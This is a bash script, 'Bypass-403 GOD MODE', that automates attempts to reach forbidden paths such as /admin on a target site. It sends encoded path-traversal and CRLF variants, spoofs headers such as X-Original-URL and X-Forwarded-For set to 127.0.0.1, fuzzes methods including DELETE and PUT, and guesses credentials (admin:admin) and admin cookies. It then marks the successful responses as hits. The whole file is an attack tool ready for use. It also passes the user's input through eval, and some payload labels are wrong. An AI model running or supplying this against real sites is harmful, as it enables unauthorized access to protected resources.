#!/bin/bash

# Bypass-403 GOD MODE
# Usage: ./bypass-403-god.sh https://example.com /admin

figlet "Bypass-403" | cowsay -f tux 2>/dev/null || figlet "Bypass-403"
echo -e "\033[1;33m[+] God Mode: Parallel, Deep Fuzz, Smart Filter\033[0m"
echo "[*] By Iam_J0ker (NoTrack Expanded)"

if [ -z "$1" ] || [ -z "$2" ]; then
    echo -e "\033[1;31m[-] Error: Missing arguments.\033[0m"
    echo "Usage: $0 <URL> <PATH>"
    exit 1
fi

BASE_URL="$1"
TARGET_PATH="$2"
FULL_URL="${BASE_URL}${TARGET_PATH}"

# Colors
GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

# Temp file for results
RESULTS_FILE=$(mktemp)
trap "rm -f $RESULTS_FILE" EXIT

echo -e "${CYAN}[*] Launching Parallel Scan on ${FULL_URL} ...${NC}\n"

# Helper: Run curl and append to results file
run_test() {
    local url="$1"
    local desc="$2"
    local extra_headers="$3"
    
    # Build curl command
    local cmd="curl -k -s -o /dev/null -w '%{http_code},%{size_download},%{url_effective}'"
    if [ -n "$extra_headers" ]; then
        cmd="$cmd $extra_headers"
    fi
    cmd="$cmd '$url'"
    
    # Execute silently
    result=$(eval $cmd 2>/dev/null)
    
    # Parse output
    http_code=$(echo "$result" | cut -d',' -f1)
    size=$(echo "$result" | cut -d',' -f2)
    final_url=$(echo "$result" | cut -d',' -f3)
    
    # Filter Logic:
    # 200 = Success
    # 301/302/307/308 = Redirect (often leads to bypassed content)
    # 403/404 = Blocked (unless we want to see them, but usually noise)
    # We highlight 2xx and 3xx
    
    if [[ "$http_code" =~ ^2[0-9][0-9]$ ]] || [[ "$http_code" =~ ^3[0-9][0-9]$ ]]; then
        color=$GREEN
        status="[+] HIT"
    else
        color=$NC
        status="[ ] Miss"
    fi
    
    echo -e "${color}${status} ${http_code} (${size}B)${NC} | ${desc}"
    echo "    URL: ${final_url}"
    echo ""
}

# --- BATCH 1: PATH TRAVERSAL & NORMALIZATION ---
echo -e "${YELLOW}[1/6] Path Normalization & Traversal...${NC}"

run_test "${BASE_URL}${TARGET_PATH}" "Original"
run_test "${BASE_URL}%2e/${TARGET_PATH}" "Encoded Dot (/../)"
run_test "${BASE_URL}${TARGET_PATH}/." "Trailing Dot"
run_test "${BASE_URL}//${TARGET_PATH}//" "Double Slashes"
run_test "${BASE_URL}/./${TARGET_PATH}/./" "Dot Segments"
run_test "${BASE_URL}${TARGET_PATH}%20" "Trailing Space"
run_test "${BASE_URL}${TARGET_PATH}%09" "Trailing Tab"
run_test "${BASE_URL}${TARGET_PATH}?" "Empty Query"
run_test "${BASE_URL}${TARGET_PATH}.html" "Append .html"
run_test "${BASE_URL}${TARGET_PATH}/?anything" "Dir + Param"
run_test "${BASE_URL}${TARGET_PATH}#" "Trailing Hash"
run_test "${BASE_URL}${TARGET_PATH}/*" "Glob Char"
run_test "${BASE_URL}${TARGET_PATH}.php" "Append .php"
run_test "${BASE_URL}${TARGET_PATH}.json" "Append .json"
run_test "${BASE_URL}${TARGET_PATH}..;/index.html" "IIS/Java Semicolon"
run_test "${BASE_URL}${TARGET_PATH};/" "Semicolon Trailing"
run_test "${BASE_URL}${TARGET_PATH}%0d/" "CRLF Injection"
run_test "${BASE_URL}${TARGET_PATH}%0a/" "LF Injection"
run_test "${BASE_URL}${TARGET_PATH}%252e%252e/" "Double Encoded Dot"
run_test "${BASE_URL}${TARGET_PATH}%252f" "Double Encoded Slash"
run_test "${BASE_URL}${TARGET_PATH}%2F" "Encoded Forward Slash"
run_test "${BASE_URL}${TARGET_PATH}%5C" "Backslash Variant"

# --- BATCH 2: HEADER FUZZING (PROXY & CLOUD) ---
echo -e "\n${YELLOW}[2/6] Proxy & Cloud Header Spoofing...${NC}"

run_test "${BASE_URL}${TARGET_PATH}" "X-Original-URL" "-H 'X-Original-URL: ${TARGET_PATH}'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Custom-IP" "-H 'X-Custom-IP-Authorization: 127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Forwarded-For (HTTP)" "-H 'X-Forwarded-For: http://127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Forwarded-For (Port)" "-H 'X-Forwarded-For: 127.0.0.1:80'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Rewrite-URI" "-H 'X-Rewrite-URI: ${TARGET_PATH}'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Host" "-H 'X-Host: 127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Forwarded-Host" "-H 'X-Forwarded-Host: 127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Iis-Security-Nameless" "-H 'X-Iis-Security-Nameless: 1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Wap-Profile" "-H 'X-Wap-Profile: 1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Audience" "-H 'X-Audience: 1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Proxy-ReWrite" "-H 'X-Proxy-ReWrite: ${TARGET_PATH}'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Via" "-H 'X-Via: 127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Real-IP" "-H 'X-Real-IP: 127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Forwarded-Server" "-H 'X-Forwarded-Server: 127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Forwarded-Path" "-H 'X-Forwarded-Path: ${TARGET_PATH}'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Orig-URL" "-H 'X-Orig-URL: ${TARGET_PATH}'"
run_test "${BASE_URL}${TARGET_PATH}" "CF-Access-Client-Id" "-H 'CF-Access-Client-Id: test'"
run_test "${BASE_URL}${TARGET_PATH}" "True-Client-IP" "-H 'True-Client-IP: 127.0.0.1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Amzn-Trace-Id" "-H 'X-Amzn-Trace-Id: 1'"
run_test "${BASE_URL}${TARGET_PATH}" "X-Forwarded-Chain" "-H 'X-Forwarded-For: 127.0.0.1, 127.0.0.2, 127.0.0.3'"
run_test "${BASE_URL}${TARGET_PATH}" "Via" "-H 'Via: 1.1 localhost'"
run_test "${BASE_URL}${TARGET_PATH}" "From" "-H 'From: admin@localhost'"

# --- BATCH 3: METHOD VARIATIONS ---
echo -e "\n${YELLOW}[3/6] HTTP Method Fuzzing...${NC}"

run_test "${BASE_URL}${TARGET_PATH}" "GET" ""
run_test "${BASE_URL}${TARGET_PATH}" "POST" "-X POST"
run_test "${BASE_URL}${TARGET_PATH}" "POST CL:0" "-X POST -H 'Content-Length: 0'"
run_test "${BASE_URL}${TARGET_PATH}" "PUT" "-X PUT"
run_test "${BASE_URL}${TARGET_PATH}" "DELETE" "-X DELETE"
run_test "${BASE_URL}${TARGET_PATH}" "PATCH" "-X PATCH"
run_test "${BASE_URL}${TARGET_PATH}" "PROPFIND" "-X PROPFIND"
run_test "${BASE_URL}${TARGET_PATH}" "MKCOL" "-X MKCOL"
run_test "${BASE_URL}${TARGET_PATH}" "MOVE" "-X MOVE"
run_test "${BASE_URL}${TARGET_PATH}" "COPY" "-X COPY"
run_test "${BASE_URL}${TARGET_PATH}" "OPTIONS" "-X OPTIONS"
run_test "${BASE_URL}${TARGET_PATH}" "TRACE" "-X TRACE"
run_test "${BASE_URL}${TARGET_PATH}" "HEAD" "-X HEAD"

# --- BATCH 4: CASE & UNICODE ---
echo -e "\n${YELLOW}[4/6] Case Sensitivity & Unicode...${NC}"

lower_path=$(echo "$TARGET_PATH" | tr '[:upper:]' '[:lower:]')
upper_path=$(echo "$TARGET_PATH" | tr '[:lower:]' '[:upper:]')

run_test "${BASE_URL}${lower_path}" "Lowercase Path" ""
run_test "${BASE_URL}${upper_path}" "Uppercase Path" ""
run_test "${BASE_URL}${TARGET_PATH}%EF%BC%8F" "Fullwidth Slash" ""
run_test "${BASE_URL}${TARGET_PATH}%E2%81%AF" "Superscript Slash" ""

# --- BATCH 5: AUTH & COOKIES ---
echo -e "\n${YELLOW}[5/6] Auth & Cookie Spoofing...${NC}"

run_test "${BASE_URL}${TARGET_PATH}" "Admin Cookie" "-b 'admin=true; session=valid'"
run_test "${BASE_URL}${TARGET_PATH}" "Basic Auth" "-u 'admin:admin'"
run_test "${BASE_URL}${TARGET_PATH}" "Bearer Token" "-H 'Authorization: Bearer valid_token_123'"
run_test "${BASE_URL}${TARGET_PATH}" "Origin Local" "-H 'Origin: http://localhost'"
run_test "${BASE_URL}${TARGET_PATH}" "User-Agent Mozilla" "-A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'"

# --- BATCH 6: ARCHIVE & FINAL CHECK ---
echo -e "\n${YELLOW}[6/6] Archive & Final Checks...${NC}"

# Check if jq is installed
if command -v jq &> /dev/null; then
    archive_result=$(curl -s "https://archive.org/wayback/available?url=${FULL_URL}" 2>/dev/null)
    available=$(echo "$archive_result" | jq -r '.archived_snapshots.closest.available // "false"' 2>/dev/null)
    url=$(echo "$archive_result" | jq -r '.archived_snapshots.closest.url // "N/A"' 2>/dev/null)
    
    if [ "$available" = "true" ]; then
        echo -e "${GREEN}[+] Found in Archive: ${url}${NC}"
    else
        echo "[ ] Not found in Archive snapshots."
    fi
else
    echo "[!] 'jq' not found. Skipping detailed Archive JSON parsing."
    curl -s "https://archive.org/wayback/available?url=${FULL_URL}" 2>/dev/null | head -c 100
    echo ""
fi

echo -e "\n${YELLOW}[*] Scan Complete. Look for [GREEN] [+] HIT [/GREEN] lines above.${NC}"